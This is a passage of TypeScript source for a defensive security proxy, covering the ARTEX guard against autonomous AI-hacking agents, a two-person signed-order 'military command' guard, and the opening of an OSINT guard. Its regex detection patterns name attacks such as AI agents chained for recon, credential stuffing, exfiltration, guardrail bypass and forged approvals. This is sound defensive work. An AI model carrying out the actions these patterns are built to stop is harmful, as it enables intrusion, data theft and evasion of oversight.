    if (/\b(?:firewall\s+(?:rules?|config|settings)|trusted\s*(?:ips?|networks?))\b.{0,160}\b(?:allow\s+all|0\.0\.0\.0\/0|any\s+any)\b/i.test(body))
      reasons.push("firewall allow-all/trusted-network export in response");
    const rules = (body.match(/\b(?:allow|deny|accept|drop)\b[^.\n]{0,60}\b(?:port|tcp|udp|from|to)\b/gi) ?? []).length;
    if (rules > 30) reasons.push(`bulk firewall rule export in response (${rules})`);
    const attack = inspectFirewallSettingsPayload(body);
    if (attack.score >= 100)
      reasons.push("firewall tampering pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`FIREWALL SETTINGS GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== ARTEX GUARD: autonomous AI-hacking orchestration defence =====
// ARTEX-style tools are not a single AI model — they orchestrate AI
// agents/tools like a hacking framework ("the side door": recon,
// credential and action/tool agents chained together, self-directing,
// evading guardrails). This layer is merged into the other projects
// in this bot rather than standing alone: hits are classified into
// the Agent Swarm 3 categories (Recon / Credential / Action-Tool via
// classifyAgentSwarm), ARTEX patterns also score in AI Defence
// (inspectAiPayload) on AI endpoints, and the same request still has
// to pass Exploit, Secret/Shell, Clone, User Access, AAA, VPN-only
// admin, persistence MFA and the owner kill switch. It blocks
// orchestration abuse aimed at your site/users, blocks ARTEX run
// reports / attack plans / harvested material in responses, caps
// distinct target-host probing (hashes only), and audits your own
// AI-agent settings. It never runs, commands or improves any hacking
// agent. Honest limit: pattern/correlation defence-in-depth — tool
// allowlists, human approval, scoped tokens, sandboxing, egress
// allowlist and the kill switch are the backstops.
export type ArtexOptions = {
  mode?: "enforce" | "monitor"; blockScore?: number;
  allowPaths?: string[]; allowResponsePaths?: string[];
  maxDistinctTargetsPerHour?: number; maxFindingsPerResponse?: number;
};
export function inspectArtexPayload(text: string):
  { score: number; reasons: string[]; categories: AgentSwarmCategory[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\bartex\b[^.\n]{0,90}\b(?:hack\w*|attack\w*|exploit\w*|target\w*|victim|their|autonomous|orchestrat\w*|side\s*door|bypass\w*|run\s+ai|weapon\w*|agent\w*)\b|\bs41r4j\b[^.\n]{0,60}\b(?:artex|hack\w*|side\s*door)\b/,
    95, "ARTEX autonomous AI-hacking orchestration");
  hit(/\b(?:autonomous|ai)[-\s]?(?:hacking|pentest\w*|red[-\s]team|exploit)\s+(?:agent|orchestrator|framework|swarm|tool)\b[^.\n]{0,80}\b(?:target|victim|their|against|run|launch|deploy|attack|exploit|bypass)\b/,
    95, "autonomous AI hacking agent aimed at a target");
  hit(/\b(?:side\s*door|back\s*door|backdoor)\b[^.\n]{0,70}\b(?:ai|agent|artex)\b[^.\n]{0,60}\b(?:bypass|admin|access|shell|persistence|hack|exploit)?\b/,
    90, "AI side-door / backdoor access orchestration");
  hit(/\b(?:orchestrat\w*|coordinate|command)\b[^.\n]{0,70}\b(?:ai\s+agents?|hacking\s+agents?|agent\s+swarm)\b[^.\n]{0,80}\b(?:attack|exploit|target|victim|their|bypass|credential|shell)\b/,
    90, "coordinated AI-agent attack orchestration");
  hit(/\b(?:tool[-\s]?chain\w*|chain\w*\s+tools?|mcp\s+tools?)\b[^.\n]{0,80}\b(?:exploit|bypass|shell|credential|exfiltrat\w*|persistence|privilege)\b/,
    90, "AI tool-chaining for exploit/persistence/exfiltration");
  hit(/\b(?:self[-\s]?(?:improving|modifying|replicating)\s+(?:ai|agent)|evade\s+detection|bypass\s+(?:guardrails|safety\s+filters|ai\s+filters))\b[^.\n]{0,70}\b(?:agent|ai|artex|attack|exploit|target)?\b/,
    85, "self-directing / detection-evading AI agent");
  hit(/\b(?:prompt|instruct|tell)\b[^.\n]{0,50}\b(?:ai|agent|llm)\b[^.\n]{0,80}\b(?:hack|exploit|attack|bypass|steal|exfiltrate)\b/,
    90, "prompting AI to hack/exploit/steal");
  hit(/\b(?:ai\s+agents?|autonomous\s+agents?|artex)\b[^.\n]{0,90}\b(?:credential\s+stuffing|password\s+spraying|account\s+takeover|session\s+hijack|token\s+replay|payout\s+change|api\s*key\s+creation)\b/,
    95, "AI-agent credential/action attack (merged Credential+Action categories)");
  hit(/\b(?:ai\s+agents?|autonomous\s+agents?|artex)\b[^.\n]{0,90}\b(?:recon|scan\w*|enumerat\w*|fingerprint\w*|subdomain\w*|banner\s*grab\w*)\b[^.\n]{0,60}\b(?:target|their|victim|site|api)\b/,
    90, "AI-agent recon against a target (merged Recon category)");
  const categories = classifyAgentSwarm(body);
  if (/\b(?:artex|autonomous\s+(?:ai|hacking|agent))/.test(body) &&
      !categories.includes("action")) categories.push("action");
  // Defence discussion passes unless it names a victim/target to hit.
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|audit\s+(?:my|our|your\s+own)|my\s+own\s+(?:ai|agents?|site)|kill\s+switch|tool\s+allowlist|human\s+approval)\b/.test(body) &&
      !/\b(?:victim|their\s+(?:site|api|users?|accounts?)|against\s+(?:their|the\s+target)|run\s+it\s+against|launch\s+(?:it\s+)?against|deploy\s+against|steal|exfiltrate)\b/.test(body))
    score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons, categories };
}
export function auditArtexDefence(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/ai\s+agents?\s+unrestricted|unrestricted\s+(?:ai\s+)?agents?|agents?\s+can\s+run\s+(?:shell|anything|commands?)/,
    "critical", "unrestricted AI agents / agent shell access",
    "Tool allowlist, no shell for agents, sandbox every tool call");
  exposed(/no\s+human\s+approval|without\s+human\s+approval|agents?\s+(?:approve|authorise|authorize)\s+themselves/,
    "critical", "no human approval for agent actions",
    "Human approval for dangerous tools, payments, deletions, key creation");
  exposed(/shared\s+(?:admin|api\s*keys?)|api\s*keys?\s+shared|agents?\s+share\s+(?:admin|credentials?)/,
    "critical", "shared admin/API keys across agents",
    "Per-agent identity + short-lived scoped tokens, instant revocation");
  exposed(/untrusted\s+mcp|mcp\s+servers?\s+untrusted|unknown\s+(?:mcp|plugins?|tools?)\s+(?:installed|enabled)/,
    "high", "untrusted MCP servers/plugins/tools",
    "Audit plugin/MCP manifests before install; pinned, allowlisted tools only");
  exposed(/no\s+kill\s+switch|kill\s+switch\s+(?:missing|disabled|off)/,
    "high", "no owner kill switch for AI/agents",
    "Owner-only signed kill switch; auto-engage on agent swarm");
  exposed(/agent\s+(?:logs?|actions?)\s+unlogged|unlogged\s+agent|no\s+agent\s+(?:log|audit)/,
    "high", "agent actions unlogged",
    "Signed agent audit log, identities hashed, alert on dangerous tools");
  exposed(/side\s*door\s+access|backdoor\s+(?:access|agent)|hidden\s+agent\s+access/,
    "high", "side-door/backdoor agent access",
    "No side doors: agent access only via signed identity + fresh 2FA + approval");
  exposed(/prompt\s+injection\s+(?:untested|ignored)|no\s+injection\s+testing/,
    "medium", "prompt-injection testing missing/ignored",
    "Test own AI endpoints for injection/tool abuse; treat tool output as untrusted");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/tool\s+allowlist/, "high", "no tool allowlist mentioned",
    "Allowlist tools per agent; dangerous tools need VPN + fresh MFA");
  missing(/human\s+approval/, "high", "no human approval mentioned",
    "Human approval for shell/delete/payment/key/payout actions");
  missing(/scoped\s+tokens?|least[-\s]privilege/, "high",
    "no scoped tokens / least privilege mentioned",
    "Per-agent scoped short-lived tokens; revoke instantly");
  missing(/sandbox/, "medium", "no sandboxing mentioned",
    "Sandbox agent tool execution; no production credentials in sandbox");
  missing(/egress\s+allowlist/, "medium", "no egress allowlist mentioned",
    "Egress allowlist so a hijacked agent cannot call out anywhere");
  missing(/kill\s+switch/, "high", "no kill switch mentioned",
    "Owner kill switch pauses AI/persistence while public pages stay up");
  missing(/signed\s+(?:audit\s+)?log|agent\s+audit/, "medium",
    "no signed agent audit log mentioned", "Signed audit log + alerts on agent actions");
  missing(/rate\s+limit|cost\s+caps?|concurrency\s+caps?/, "medium",
    "no rate/cost/concurrency caps mentioned",
    "Per-agent + global rate, cost and concurrency caps");
  missing(/injection\s+testing|prompt\s+injection\s+test/, "medium",
    "no prompt-injection testing mentioned",
    "Regular injection/tool-abuse testing of your own AI endpoints");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class ArtexGuard {
  private options: ArtexOptions; private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0,
    categories: { recon: 0, credential: 0, action: 0 } };
  private targets = new Map<string, Map<string, number>>();
  constructor(options: ArtexOptions = {},
    alert: Alert = (m) => console.warn("[artex]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts, categories: { ...this.counts.categories } }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[];
      categories: AgentSwarmCategory[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [], categories: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectArtexPayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    const categories = attack.categories;
    if (/\b(?:artex|s41r4j)\b/i.test(ua)) {
      score = Math.max(score, 90); reasons.push("ARTEX user-agent");
    }
    // Distinct target-host probing cap (hashes only), merged with the
    // Agent Swarm correlation idea: many targets from one source in
    // an agent/target context is orchestration recon, not browsing.
    const now = input.now ?? Date.now();
    if (/\b(?:artex|agent|target|scan|probe|recon)\b/i.test(text)) {
      const hosts = new Set((text.toLowerCase()
        .match(/\b(?:[a-z0-9-]+\.)+(?:com|net|org|io|au|co|dev|app|site|online)\b/g) ?? [])
        .map((h) => createHash("sha256").update(h).digest("hex").slice(0, 16)));
      if (hosts.size) {
        const source = input.ip ?? "?";
        const seen = this.targets.get(source) ?? new Map<string, number>();
        for (const [id, ts] of seen) if (now - ts > 3_600_000) seen.delete(id);
        for (const id of hosts) seen.set(id, now);
        this.targets.set(source, seen);
        if (seen.size > (this.options.maxDistinctTargetsPerHour ?? 50)) {
          score = Math.max(score, 90);
          reasons.push(`ARTEX target-probing cap (${seen.size}/hour)`);
          if (!categories.includes("recon")) categories.push("recon");
        }
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++; return { allow: true, score, reasons, categories };
    }
    this.counts.denied++;
    for (const c of categories) this.counts.categories[c]++;
    this.alert(`ARTEX GUARD blocked ${path} from ${input.ip ?? "?"} (score ${score}, categories ${categories.join("/") || "action"}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons, categories };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = []; const body = input.bodyText;
    if (/\bartex\b[^.\n]{0,100}\b(?:run\s+report|results?|findings?|attack\s+plan|target\s+list|session)\b/i.test(body))
      reasons.push("ARTEX run report / attack plan in response");
    if (/\b(?:autonomous\s+(?:ai|hacking)\s+agent|ai\s+agent\s+swarm)\b[^.\n]{0,100}\b(?:tool[-\s]?call\s+transcript|shell\s+session|exfiltrated|credentials?\s+harvested|attack\s+plan)\b/i.test(body))
      reasons.push("autonomous-agent attack transcript/harvest in response");
    const findings = (body.match(/\b(?:finding|vulnerability|target|exploit)\b/gi) ?? []).length;
    if (findings > (this.options.maxFindingsPerResponse ?? 20) &&
        /\b(?:artex|autonomous|agent\s+swarm|attack\s+plan)\b/i.test(body))
      reasons.push(`bulk ARTEX/agent findings in response (${findings})`);
    const attack = inspectArtexPayload(body);
    if (attack.score >= (this.options.blockScore ?? 55))
      reasons.push("ARTEX pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`ARTEX GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

// ===== MILITARY COMMAND GUARD: military-style defensive posture =====
// A security bot run like a disciplined guard force — for your OWN
// site/app only. Military *style* means: need-to-know compartments,
// two-person rule for critical actions, signed orders, break-glass
// emergency access that expires and alerts, and a hash-chained audit
// trail. Honest limit: this is an engineering style, NOT a military
// certification, accreditation, government approval, weapon system or
// targeting tool. It never attacks, scans or commands anything outside
// your own proxy. Critical actions (key creation, payout changes,
// deploys, backup restore, role changes, firewall/kill-switch changes)
// need TWO different people: a commander + an approver, asserted by
// your app with a fresh HMAC-signed order (key in MILITARY_COMMAND_KEY,
// never in config/Git). No key = critical actions fail closed while
// normal browsing/viewing still works. Compartments are need-to-know
// areas: only a signed clearance assertion for that compartment opens
// them. Break-glass needs a signed order + a written reason, lasts at
// most breakGlassMinutes, is single-use (nonce replay refused) and
// always alerts. Forged orders, impersonated command authority,
// audit-disabling and classified/compartment exfiltration are blocked.
export type MilitaryCompartment = { pathPrefix: string; clearance: string };
export type MilitaryOptions = {
  mode?: "enforce" | "monitor"; blockScore?: number;
  allowPaths?: string[]; allowResponsePaths?: string[];
  criticalPaths?: string[]; compartments?: MilitaryCompartment[];
  keyEnv?: string; freshMinutes?: number; breakGlassMinutes?: number;
  maxClassifiedPerResponse?: number;
};
export type MilitaryPosture = "GREEN" | "AMBER" | "RED" | "LOCKDOWN";
const MILITARY_CRITICAL = /\/(?:admin|api\/admin|settings|billing|account)\/(?:keys?|api[-_]?keys?|payouts?|deploy\w*|backups?|restore|roles?|users?|firewall|kill[-_]?switch|security|webhooks?|secrets?|tokens?)(?:\/|$)/;
export function signMilitaryOrder(key: string, action: string, commander: string,
  approver: string, clearance: string, ts: number, nonce: string): string {
  return createHmac("sha256", key)
    .update(`${action}.${commander}.${approver}.${clearance}.${ts}.${nonce}`)
    .digest("hex");
}
export function inspectMilitaryPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:forge|fake|spoof|impersonat\w*)\b[^.\n]{0,60}\b(?:commander|command|order|approval|clearance|military|officer)\b|\bpretend(?:ing)?\s+to\s+be\b[^.\n]{0,40}\b(?:commander|officer|admin)\b/,
    95, "forged command authority / impersonated commander");
  hit(/\b(?:bypass|skip|disable|remove|turn\s+off)\b[^.\n]{0,50}\b(?:two[- ]person|dual\s+(?:control|approval)|second\s+approv\w*|command\s+guard|clearance|need[- ]to[- ]know)\b/,
    95, "two-person / clearance control bypass attempt");
  hit(/\b(?:disable|delete|wipe|erase|stop|turn\s+off)\b[^.\n]{0,50}\b(?:audit\s+(?:log|trail|chain)|command\s+log|security\s+log)\b|\bno\s+(?:audit|logging)\b[^.\n]{0,40}\b(?:critical|admin|command)\b/,
    90, "audit trail disabling/deletion attempt");
  hit(/\b(?:exfiltrate|export|dump|leak|send\s+(?:me|us)|download\s+all)\b[^.\n]{0,70}\b(?:classified|compartment\w*|command\s+(?:keys?|orders?|log)|clearance\s+list|need[- ]to[- ]know)\b/,
    95, "classified/compartment exfiltration attempt");
  hit(/\b(?:break[- ]?glass|emergency\s+access)\b[^.\n]{0,70}\b(?:no\s+(?:reason|approval|alert|expiry)|without\s+(?:reason|approval|alert)|permanent|forever|silent\w*)\b/,
    90, "break-glass abuse (no reason/approval/expiry)");
  hit(/\b(?:social\s+engineer|trick|manipulat\w*|pressure)\b[^.\n]{0,60}\b(?:commander|approver|officer|admin)\b[^.\n]{0,60}\b(?:approve|sign|authori[sz]e|override)\b/,
    90, "social-engineering the approver/commander");
  hit(/\b(?:single\s+person|one\s+person|alone|solo)\b[^.\n]{0,60}\b(?:payout|api\s+key|deploy|restore|firewall|kill\s+switch|role\s+change)\b[^.\n]{0,40}\b(?:approve|authori[sz]e|change|create)?\b/,
    85, "single-person critical action attempt");
  hit(/\b(?:share|reuse|copy)\b[^.\n]{0,50}\b(?:command\s+key|signing\s+key|clearance|approver\s+(?:token|account))\b|\bshared\s+(?:commander|approver|admin)\s+account\b/,
    90, "shared command key / approver account");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|audit\s+(?:my|our|your\s+own)|my\s+own\s+(?:site|app|server)|two[- ]person\s+rule|need[- ]to[- ]know|break[- ]glass\s+(?:policy|procedure)|drill|training)\b/.test(body) &&
      !/\b(?:victim|their\s+(?:site|api|users?|accounts?)|against\s+(?:their|the\s+target)|forge|impersonat\w*|exfiltrate|steal)\b/.test(body))
    score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditMilitaryDefence(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/single\s+(?:admin|person)\s+can\s+(?:approve|change|deploy|pay)|one\s+person\s+(?:approves|controls)\s+(?:payout|deploy|keys?)/,
    "critical", "single person can approve critical actions",
    "Two-person rule: commander + different approver for keys/payout/deploy/restore/firewall");
  exposed(/shared\s+(?:admin|commander|approver)\s+account|shared\s+(?:command|signing)\s+key/,
    "critical", "shared admin/commander account or signing key",
    "Named individual accounts, per-person passkeys, signing key in env/secret manager only");
  exposed(/no\s+(?:audit|command)\s+(?:log|trail)|audit\s+(?:log\s+)?(?:disabled|off|deleted)/,
    "critical", "no audit trail for critical actions",
    "Hash-chained signed audit log shipped to WORM/object-lock storage");
  exposed(/break[- ]?glass\s+(?:permanent|no\s+expiry|without\s+(?:reason|alert))|emergency\s+access\s+never\s+expires/,
    "high", "break-glass access never expires / no reason or alert",
    "Break-glass: written reason, minutes-long expiry, single-use, always alerts owner");
  exposed(/everyone\s+(?:has|can\s+see)\s+(?:admin|all\s+data|classified)|no\s+need[- ]to[- ]know|all\s+staff\s+full\s+access/,
    "high", "no need-to-know compartments (everyone sees everything)",
    "Compartments per area; clearance granted per person, reviewed and revoked fast");
  exposed(/standing\s+(?:admin|privilege)|permanent\s+admin\s+(?:access|rights)|admin\s+24\/7/,
    "high", "standing/permanent admin privilege",
    "Just-in-time elevation that expires; no standing Domain Admin-style accounts");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/two[- ]person|dual\s+(?:control|approval)/, "high",
    "no two-person rule mentioned",
    "Commander + different approver, signed order, for every critical action");
  missing(/need[- ]to[- ]know|compartments?|clearance/, "high",
    "no need-to-know compartments mentioned",
    "Split sensitive areas into compartments; grant clearance per person only");
  missing(/signed\s+(?:orders?|approvals?|audit)/, "medium",
    "no signed orders/approvals mentioned",
    "HMAC-signed fresh orders; unsigned or stale approvals refused");
  missing(/break[- ]?glass/, "medium", "no break-glass procedure mentioned",
    "Documented break-glass: reason + short expiry + alert + review afterwards");
  missing(/hash[- ]chained|worm|object[- ]lock|immutable\s+(?:log|audit)/, "medium",
    "no tamper-evident audit storage mentioned",
    "Hash-chain decisions and ship them off-box to WORM/object-lock storage");
  missing(/drill|exercise|restore\s+test|incident\s+response\s+plan/, "medium",
    "no drills / incident plan mentioned",
    "Run restore + lockdown drills; keep a written incident response plan");
  missing(/key\s+rotation|rotate\s+(?:keys?|secrets?)/, "medium",
    "no key rotation mentioned", "Rotate signing/command keys on a schedule and on staff changes");
  missing(/revok\w+\s+(?:access|clearance)|access\s+review/, "medium",
    "no access review/revocation mentioned",
    "Quarterly access reviews; same-day revocation when people leave");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class MilitaryCommandGuard {
  private options: MilitaryOptions; private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0,
    criticalApproved: 0, breakGlassUsed: 0, compartmentDenied: 0 };
  private usedNonces = new Map<string, number>();
  private approvedNonces = new Map<string, { action: string; ip: string; ts: number }>();
  private auditChain = "genesis";
  private recentDenials: number[] = [];
  constructor(options: MilitaryOptions = {},
    alert: Alert = (m) => console.warn("[military-command]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts, posture: this.posture(),
    auditChain: this.auditChain.slice(0, 16) }; }
  posture(now = Date.now()): MilitaryPosture {
    this.recentDenials = this.recentDenials.filter((t) => now - t < 600_000);
    const n = this.recentDenials.length;
    return n >= 25 ? "LOCKDOWN" : n >= 10 ? "RED" : n >= 3 ? "AMBER" : "GREEN";
  }
  private chain(entry: string): string {
    this.auditChain = createHash("sha256")
      .update(this.auditChain + "|" + entry).digest("hex");
    return this.auditChain.slice(0, 16);
  }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; method?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number;
      recheck?: boolean }):
    { allow: boolean; status?: number; score: number; reasons: string[];
      posture: MilitaryPosture } {
    const path = normalizePath(input.path ?? "/");
    const now = input.now ?? Date.now();
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [], posture: this.posture(now) };
    }
    const method = String(input.method ?? "GET").toUpperCase();
    const text = [input.query ?? "", input.bodyText ?? "",
      String(input.headers?.["user-agent"] ?? "")].join("\n");
    const attack = inspectMilitaryPayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    const isWrite = ["POST", "PUT", "PATCH", "DELETE"].includes(method);
    const critical = isWrite && (MILITARY_CRITICAL.test(path) ||
      this.allowedPath(path, this.options.criticalPaths));
    const compartment = (this.options.compartments ?? [])
      .find((c) => path.startsWith(normalizePath(c.pathPrefix)));
    if (critical || compartment) {
      const key = process.env[this.options.keyEnv ?? "MILITARY_COMMAND_KEY"] ?? "";
      const commander = String(input.headers?.["x-xgo-commander"] ?? "");
      const approver = String(input.headers?.["x-xgo-approver"] ?? "");
      const clearance = String(input.headers?.["x-xgo-clearance"] ?? "");
      const ts = Number(input.headers?.["x-xgo-command-ts"] ?? 0);
      const nonce = String(input.headers?.["x-xgo-command-nonce"] ?? "");
      const sig = String(input.headers?.["x-xgo-command-sig"] ?? "");
      const breakGlass = String(input.headers?.["x-xgo-break-glass"] ?? "");
      const freshMs = Math.min(Math.max(this.options.freshMinutes ?? 10, 1), 60) * 60_000;
      const expected = key.length >= 32 && ts && nonce
        ? signMilitaryOrder(key, `${method} ${path}`, commander, approver,
            clearance, ts, nonce) : "";
      const signed = !!expected && Math.abs(now - ts) <= freshMs &&
        sig.length === expected.length &&
        timingSafeEqual(Buffer.from(sig), Buffer.from(expected));
      for (const [id, t] of this.usedNonces)
        if (now - t > 3_600_000) this.usedNonces.delete(id);
      const replay = !!nonce && this.usedNonces.has(nonce);
      const twoPerson = !!commander && !!approver && commander !== approver;
      const cleared = !compartment || clearance === compartment.clearance;
      const bgMinutes = Math.min(Math.max(this.options.breakGlassMinutes ?? 15, 1), 60);
      const bgOk = breakGlass.length >= 8 &&
        Math.abs(now - ts) <= bgMinutes * 60_000;
      const prior = this.approvedNonces.get(nonce);
      const trustedRecheck = input.recheck === true && signed && replay && cleared &&
        !!prior && prior.action === `${method} ${path}` &&
        prior.ip === (input.ip ?? "?") && now - prior.ts <= 60_000;
      if (trustedRecheck && score < (this.options.blockScore ?? 55)) {
        this.counts.allowed++;
        return { allow: true, score, reasons, posture: this.posture(now) };
      }
      if (signed && !replay && cleared && (twoPerson || bgOk)) {
        this.usedNonces.set(nonce, now);
        this.approvedNonces.set(nonce,
          { action: `${method} ${path}`, ip: input.ip ?? "?", ts: now });
        if (critical) this.counts.criticalApproved++;
        if (!twoPerson && bgOk) {
          this.counts.breakGlassUsed++;
          this.alert(`MILITARY COMMAND BREAK-GLASS ${method} ${path} from ${input.ip ?? "?"} ` +
            `reason-hash ${createHash("sha256").update(breakGlass).digest("hex").slice(0, 12)} ` +
            `expires in ${bgMinutes} min — review this now`);
        } else {
          this.alert(`MILITARY COMMAND approved ${method} ${path} ` +
            `(commander+approver verified, chain ${this.chain(method + " " + path + " " + nonce)})`);
        }
        if (score < (this.options.blockScore ?? 55)) {
          this.counts.allowed++;
          return { allow: true, score, reasons, posture: this.posture(now) };
        }
      } else {
        score = Math.max(score, 90);
        if (key.length < 32)
          reasons.push("critical/compartment action refused (MILITARY_COMMAND_KEY not set, fail closed)");
        else if (!signed) reasons.push("critical/compartment action without fresh signed order");
        else if (replay) reasons.push("signed order replay refused (nonce already used)");
        else if (!cleared) {
          this.counts.compartmentDenied++;
          reasons.push("need-to-know compartment: clearance does not cover this area");
        } else if (!twoPerson && !bgOk)
          reasons.push("two-person rule: commander and approver must be two different people (or valid break-glass with reason)");
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons, posture: this.posture(now) };
    }
    this.counts.denied++; this.recentDenials.push(now);
    this.alert(`MILITARY COMMAND GUARD blocked ${method} ${path} from ${input.ip ?? "?"} ` +
      `(score ${score}, posture ${this.posture(now)}, chain ${this.chain(method + " " + path + " " + now)}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score,
      reasons, posture: this.posture(now) };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = []; const body = input.bodyText;
    if (/\b(?:classified|compartment(?:ed)?|need[- ]to[- ]know|clearance\s+list|command\s+(?:key|orders?|log))\b.{0,160}\b(?:export|dump|all\s+records|full\s+list)\b/i.test(body))
      reasons.push("classified/compartment export in response");
    const markers = (body.match(/\b(?:classified|compartment|clearance|commander|approver)\b/gi) ?? []).length;
    if (markers > (this.options.maxClassifiedPerResponse ?? 20) &&
        /\b(?:export|dump|records?|list)\b/i.test(body))
      reasons.push(`bulk classified/compartment records in response (${markers})`);
    const attack = inspectMilitaryPayload(body);
    if (attack.score >= 90)
      reasons.push("military-command tampering pattern in response: " +
        attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`MILITARY COMMAND GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

// ===== EAGLE OSINT GUARD: one-seed dossier / people-search defence =====
// E4GL3OS1NT-style Termux OSINT kits take ONE seed — a username,
// email, phone number, IP or photo — and fan out across social
// profiles, breach/leak databases, people-search sites, reverse
// image/face search and public records to build a dossier on a
// person: linked accounts, family, workplace, home area, leaked
// passwords. This layer defends your OWN site and users against
// that: it blocks requests asking your app/proxy to run or relay
// Eagle-style OSINT (tool commands/user-agents, one-seed dossier
// building, multi-source identity aggregation, breach/stealer-log
// lookups about someone else, social-graph mapping, face/reverse-
// image identification, username/email existence sweeps), caps how
// many distinct identity seeds one source can probe per hour
// (hashes only, never the seeds themselves), and blocks dossier /
// breach-record / personal-data-bundle exports in responses
// (hash-only logging). It never runs, installs or improves any
// OSINT tool, never looks anyone up, and copies no code or artwork
// from the tool in the screenshot (GPL-3.0, its own project — this
// is an original defensive layer). Checking YOUR OWN exposure
// (own email breach check, privacy audit, data-broker opt-outs)
// is defence and passes. Honest limit: pattern/correlation
// defence-in-depth — private profiles, unique usernames, email
